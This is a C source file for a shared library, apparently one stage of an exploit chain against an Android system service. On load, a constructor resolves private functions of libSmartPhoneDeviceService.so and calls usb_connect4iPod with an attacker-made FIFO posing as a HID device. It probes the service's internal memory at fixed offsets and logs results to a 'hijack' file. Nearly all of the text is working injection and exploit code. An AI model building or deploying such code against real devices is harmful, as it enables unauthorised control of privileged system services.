/* L1-175（修正 ABI 后的 L1.1 第②步）:
 * SPD* self() 返回 sp<SPD>&，需解引用；然后用 FIFO /data/local/tmp/fake_hidraw 调 usb_connect4iPod。
 * 期望：3 个监听者被通知 -> iAP 栈尝试 open/ioctl 该路径，日志可观察。
 */
#include <stdio.h>
#include <stdarg.h>
#include <stdint.h>
#include <unistd.h>
#include <pthread.h>
#include <dlfcn.h>
#define LOGF "/data/local/tmp/smm_hijack_result.txt"
static void jam(const char* fmt,...){FILE* f=fopen(LOGF,"a");if(!f)return;va_list ap;va_start(ap,fmt);vfprintf(f,fmt,ap);va_end(ap);fputc('\n',f);fclose(f);}
typedef void** (*SelfFn)(void);
typedef int (*Conn4Fn)(void*,int,int,const char*,int);
static SelfFn g_self; static Conn4Fn g_conn;
static void* run(void* a){
    void** slot=g_self();
    if(!slot||!*slot){ jam("SPD null"); return 0; }
    void* spd=*slot;
    jam("SPD obj=%p listeners=%u", spd, ((uint32_t*)spd)[0x24/4]);
    jam("-> usb_connect4iPod(spd, usbIndex=0, cardNo=0, /data/local/tmp/fake_hidraw, autoOn=0)");
    int r=g_conn(spd,0,0,"/data/local/tmp/fake_hidraw",0);
    jam("<- usb_connect4iPod = %d", r);
    jam("after: connected0=%u card0=%08x hid0=%08x", ((uint32_t*)spd)[0x64/4], ((uint32_t*)spd)[0x5c/4], ((uint32_t*)spd)[0x54/4]);
    return 0;
}
__attribute__((constructor)) void init(void){
    jam("=== l1_175 loaded pid=%d",getpid());
    void* L=dlopen("libSmartPhoneDeviceService.so",RTLD_NOW|RTLD_NOLOAD);
    if(!L) L=dlopen("/system/lib/libSmartPhoneDeviceService.so",RTLD_NOW);
    if(!L){ jam("no SPD"); return; }
    g_self=(SelfFn)dlsym(L,"_ZN7android23SmartPhoneDeviceService4selfEv");
    g_conn=(Conn4Fn)dlsym(L,"_ZN7android23SmartPhoneDeviceService16usb_connect4iPodEiiPKcb");
    jam("self=%p conn=%p",g_self,g_conn);
    if(!g_self||!g_conn) return;
    pthread_t t; if(pthread_create(&t,0,run,0)==0) pthread_detach(t);
}
